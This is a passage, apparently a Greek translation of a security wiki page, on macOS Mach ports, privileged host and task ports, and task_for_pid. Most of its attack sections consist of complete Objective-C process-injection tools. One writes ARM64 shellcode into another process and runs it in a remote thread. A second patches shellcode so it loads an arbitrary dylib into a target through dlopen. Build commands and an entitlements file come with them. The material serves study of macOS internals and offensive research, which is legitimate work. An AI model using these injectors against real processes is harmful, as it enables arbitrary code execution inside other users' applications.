    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Προνομιούχες θύρες

Ορισμένες ειδικές θύρες επιτρέπουν σε μια εργασία να **εκτελεί ορισμένες ευαίσθητες ενέργειες ή να αποκτά πρόσβαση σε ορισμένα ευαίσθητα δεδομένα** όταν έχει δικαιώματα **SEND** σε αυτές. Αυτές οι θύρες παρουσιάζουν ενδιαφέρον από την οπτική ενός επιτιθέμενου, τόσο λόγω των δυνατοτήτων τους όσο και λόγω της δυνατότητας **κοινής χρήσης δικαιωμάτων SEND μεταξύ εργασιών**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Ειδικές θύρες host

Αυτές οι θύρες αναπαρίστανται με έναν αριθμό.

Τα δικαιώματα **SEND** μπορούν να αποκτηθούν με κλήση της **`host_get_special_port`**, ενώ τα δικαιώματα **RECEIVE** με κλήση της **`host_set_special_port`**. Ωστόσο, και οι δύο κλήσεις απαιτούν τη θύρα **`host_priv`**, στην οποία έχει πρόσβαση μόνο ο root. Επιπλέον, στο παρελθόν ο root μπορούσε να καλέσει τη **`host_set_special_port`** και να καταλάβει αυθαίρετες θύρες, κάτι που επέτρεπε, για παράδειγμα, την παράκαμψη των υπογραφών κώδικα μέσω της κατάληψης της `HOST_KEXTD_PORT` (το SIP πλέον το αποτρέπει).

Χωρίζονται σε 2 ομάδες: Οι **πρώτες 7 θύρες ανήκουν στον kernel**· η 1 είναι η `HOST_PORT`, η 2 η `HOST_PRIV_PORT`, η 3 η `HOST_IO_MASTER_PORT` και η 7 η `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Οι θύρες που αρχίζουν **από** τον αριθμό **8** **ανήκουν σε system daemons** και οι δηλώσεις τους βρίσκονται στο [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Θύρα host**: Αν μια διεργασία έχει δικαίωμα **SEND** σε αυτήν τη θύρα, μπορεί να λάβει **πληροφορίες** για το **σύστημα** καλώντας ρουτίνες της, όπως:
  - `host_processor_info`: Λήψη πληροφοριών επεξεργαστή
  - `host_info`: Λήψη πληροφοριών host
  - `host_virtual_physical_table_info`: Πίνακας εικονικών/φυσικών σελίδων (απαιτεί MACH_VMDEBUG)
  - `host_statistics`: Λήψη στατιστικών host
  - `mach_memory_info`: Λήψη διάταξης μνήμης του kernel
- **Προνομιούχα θύρα host**: Μια διεργασία με δικαίωμα **SEND** σε αυτήν τη θύρα μπορεί να εκτελεί **προνομιούχες ενέργειες**, όπως να εμφανίζει δεδομένα εκκίνησης ή να επιχειρεί να φορτώσει μια επέκταση kernel. Η **διεργασία πρέπει να είναι root** για να αποκτήσει αυτό το δικαίωμα.
  - Επιπλέον, για να καλέσει το API **`kext_request`**, χρειάζεται να έχει και άλλα entitlements **`com.apple.private.kext*`**, τα οποία δίνονται μόνο σε εκτελέσιμα αρχεία της Apple.
  - Άλλες ρουτίνες που μπορούν να κληθούν είναι:
    - `host_get_boot_info`: Λήψη `machine_boot_info()`
    - `host_priv_statistics`: Λήψη προνομιούχων στατιστικών
    - `vm_allocate_cpm`: Δέσμευση συνεχόμενης φυσικής μνήμης
    - `host_processors`: Δικαίωμα αποστολής προς τους επεξεργαστές του host
    - `mach_vm_wire`: Διατήρηση μνήμης στη φυσική μνήμη
  - Εφόσον ο **root** μπορεί να αποκτήσει αυτό το δικαίωμα, θα μπορούσε να καλέσει τη `host_set_[special/exception]_port[s]` για να **καταλάβει ειδικές θύρες host ή θύρες εξαιρέσεων**.

Μπορείτε να **δείτε όλες τις ειδικές θύρες host** εκτελώντας:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="ειδικές-θύρες-task"></span><span class="translation-source-anchor" id="task-special-ports"></span>Ειδικές θύρες εργασιών

Πρόκειται για θύρες που προορίζονται για γνωστές υπηρεσίες. Μπορείτε να τις λάβετε ή να τις ορίσετε καλώντας την `task_[get/set]_special_port`. Μπορείτε να τις βρείτε στο `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Από [εδώ](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[δικαίωμα αποστολής στο task-self]: Η θύρα που χρησιμοποιείται για τον έλεγχο αυτού του task. Χρησιμοποιείται για την αποστολή μηνυμάτων που επηρεάζουν το task. Αυτή είναι η θύρα που επιστρέφει η **mach_task_self (βλ. Θύρες task παρακάτω)**.
- **TASK_BOOTSTRAP_PORT**\[δικαίωμα αποστολής στο bootstrap]: Η θύρα bootstrap του task. Χρησιμοποιείται για την αποστολή μηνυμάτων που ζητούν να επιστραφούν θύρες άλλων υπηρεσιών του συστήματος.
- **TASK_HOST_NAME_PORT**\[δικαίωμα αποστολής στο host-self]: Η θύρα που χρησιμοποιείται για την αίτηση πληροφοριών σχετικά με τον host στον οποίο ανήκει το task. Αυτή είναι η θύρα που επιστρέφει η **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[δικαίωμα αποστολής στο ledger]: Η θύρα που προσδιορίζει την πηγή από την οποία αυτό το task αντλεί τη wired μνήμη kernel που χρησιμοποιεί.
- **TASK_PAGED_LEDGER_PORT**\[δικαίωμα αποστολής στο ledger]: Η θύρα που προσδιορίζει την πηγή από την οποία αυτό το task αντλεί την προεπιλεγμένη διαχειριζόμενη μνήμη του.

### <span class="translation-source-anchor" id="task-ports"></span>Θύρες task

Αρχικά, το Mach δεν είχε «διεργασίες»· είχε «tasks», τα οποία θεωρούνταν περισσότερο σαν containers για νήματα. Όταν το Mach συνδυάστηκε με το BSD, **κάθε task συσχετίστηκε με μια διεργασία BSD**. Επομένως, κάθε διεργασία BSD έχει τα στοιχεία που χρειάζεται για να λειτουργεί ως διεργασία και κάθε task του Mach έχει επίσης την εσωτερική του λειτουργία (εκτός από το ανύπαρκτο pid 0, που είναι το `kernel_task`).

Υπάρχουν δύο πολύ ενδιαφέρουσες συναρτήσεις που σχετίζονται με αυτό:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Αποκτά ένα δικαίωμα SEND για τη θύρα task του task που προσδιορίζεται από το `pid` και το δίνει στο υποδεικνυόμενο `target_task_port` (που συνήθως είναι το task που έκανε την κλήση και χρησιμοποίησε το `mach_task_self()`, αλλά θα μπορούσε να είναι μια θύρα SEND σε διαφορετικό task).
- `pid_for_task(task, &pid)`: Δεδομένου ενός δικαιώματος SEND σε ένα task, βρίσκει με ποιο PID σχετίζεται αυτό το task.

Για να εκτελεί ενέργειες μέσα στο task, ένα task χρειαζόταν δικαίωμα `SEND` στον εαυτό του, καλώντας το `mach_task_self()` (το οποίο χρησιμοποιεί το `task_self_trap` (28)). Με αυτό το δικαίωμα, ένα task μπορεί να εκτελέσει διάφορες ενέργειες, όπως:

- `task_threads`: Αποκτά δικαιώματα SEND σε όλες τις θύρες task των νημάτων του task
- `task_info`: Λαμβάνει πληροφορίες για ένα task
- `task_suspend/resume`: Αναστέλλει ή συνεχίζει ένα task
- `task_[get/set]_special_port`
- `thread_create`: Δημιουργεί ένα νήμα
- `task_[get/set]_state`: Ελέγχει την κατάσταση του task
- και περισσότερα μπορείτε να βρείτε στο [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Σημειώστε ότι, με δικαίωμα SEND στη θύρα task ενός **διαφορετικού task**, είναι δυνατό να εκτελεστούν τέτοιες ενέργειες σε διαφορετικό task.

Επιπλέον, η θύρα task είναι επίσης η θύρα **`vm_map`**, η οποία επιτρέπει σε όποιον κάνει την κλήση να **διαβάζει και να τροποποιεί τη μνήμη** μέσα σε ένα task, με συναρτήσεις όπως οι `vm_read()` και `vm_write()`. Αυτό σημαίνει ότι ένα task με δικαιώματα SEND στη θύρα task ενός άλλου task μπορεί να **εγχύσει κώδικα σε εκείνο το task**.

Θυμηθείτε ότι, επειδή **ο kernel είναι επίσης task**, αν κάποιος καταφέρει να αποκτήσει **δικαιώματα SEND** στη **`kernel_task`**, θα μπορεί να κάνει τον kernel να εκτελέσει οτιδήποτε (jailbreaks).

- Καλέστε το `mach_task_self()` για να **λάβετε το όνομα** αυτής της θύρας για το task που κάνει την κλήση. Αυτή η θύρα **κληρονομείται** μόνο κατά το **`exec()`**· ένα νέο task που δημιουργείται με `fork()` αποκτά νέα θύρα task (ως ειδική περίπτωση, ένα task αποκτά επίσης νέα θύρα task μετά το `exec()`σε ένα suid binary). Ο μόνος τρόπος να δημιουργήσετε ένα task και να αποκτήσετε τη θύρα του είναι να εκτελέσετε τον ["χορό ανταλλαγής θυρών"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) κατά την εκτέλεση ενός `fork()`.
- Αυτοί είναι οι περιορισμοί πρόσβασης στη θύρα (από το `macos_task_policy` του binary `AppleMobileFileIntegrity`):
  - Αν η εφαρμογή έχει το **entitlement `com.apple.security.get-task-allow`**, διεργασίες του **ίδιου χρήστη μπορούν να προσπελάσουν τη θύρα task** (συνήθως προστίθεται από το Xcode για debugging). Η διαδικασία **notarization** δεν επιτρέπει τη χρήση του σε εκδόσεις παραγωγής.
  - Οι εφαρμογές με το **entitlement `com.apple.system-task-ports`** μπορούν να αποκτήσουν τη **θύρα task οποιασδήποτε** διεργασίας, εκτός από τον kernel. Σε παλαιότερες εκδόσεις ονομαζόταν **`task_for_pid-allow`**. Αυτό χορηγείται μόνο σε εφαρμογές της Apple.
  - Ο **Root μπορεί να προσπελάσει τις θύρες task** εφαρμογών που **δεν** έχουν μεταγλωττιστεί με **hardened** runtime (και δεν προέρχονται από την Apple).

**Η θύρα ονόματος task:** Μια έκδοση της _θύρας task_ χωρίς αυξημένα δικαιώματα. Αναφέρεται στο task, αλλά δεν επιτρέπει τον έλεγχό του. Το μόνο που φαίνεται να είναι διαθέσιμο μέσω αυτής είναι το `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>Θύρες νημάτων

Τα νήματα έχουν επίσης συσχετισμένες θύρες, οι οποίες είναι ορατές από το task που καλεί το **`task_threads`** και από τον επεξεργαστή μέσω του `processor_set_threads`. Ένα δικαίωμα SEND στη θύρα νήματος επιτρέπει τη χρήση συναρτήσεων του υποσυστήματος `thread_act`, όπως:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Οποιοδήποτε νήμα μπορεί να αποκτήσει αυτή τη θύρα καλώντας το **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-σε-thread-μέσω-task-port"></span><span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Έγχυση shellcode σε νήμα μέσω θύρας task

Μπορείτε να πάρετε ένα shellcode από:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Μεταγλωττίστε** το προηγούμενο πρόγραμμα και προσθέστε τα **entitlements**, ώστε να μπορείτε να κάνετε έγχυση κώδικα με τον ίδιο χρήστη (διαφορετικά θα χρειαστεί να χρησιμοποιήσετε **sudo**).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Για να λειτουργήσει αυτό στο iOS, χρειάζεστε το entitlement `dynamic-codesigning` ώστε να μπορείτε να κάνετε εκτελέσιμη μια περιοχή μνήμης με δυνατότητα εγγραφής.

### <span class="translation-source-anchor" id="dylib-injection-σε-thread-μέσω-task-port"></span><span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Έγχυση dylib σε νήμα μέσω Task port

Στο macOS, τα **νήματα** μπορούν να χειραγωγηθούν μέσω **Mach** ή με χρήση του **posix `pthread` api**. Το νήμα που δημιουργήσαμε στην προηγούμενη έγχυση δημιουργήθηκε με το Mach api, επομένως **δεν είναι συμβατό με posix**.

Ήταν δυνατή η **έγχυση ενός απλού shellcode** για την εκτέλεση μιας εντολής, επειδή **δεν χρειαζόταν να λειτουργεί με posix** συμβατά api, παρά μόνο με Mach. **Πιο σύνθετες εγχύσεις** θα απαιτούσαν το **νήμα** να είναι επίσης **συμβατό με posix**.

Επομένως, για τη **βελτίωση του νήματος**, θα πρέπει να καλέσει την **`pthread_create_from_mach_thread`**, η οποία θα **δημιουργήσει ένα έγκυρο pthread**. Στη συνέχεια, αυτό το νέο pthread θα μπορούσε **να καλέσει την dlopen** για να **φορτώσει μια dylib** από το σύστημα. Έτσι, αντί να γράφετε νέο shellcode για διαφορετικές ενέργειες, μπορείτε να φορτώνετε προσαρμοσμένες βιβλιοθήκες.<sup>[[2]](#references)</sup>

Μπορείτε να βρείτε **παραδείγματα dylib** στο (για παράδειγμα, εκείνη που δημιουργεί ένα log το οποίο μπορείτε στη συνέχεια να παρακολουθήσετε):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
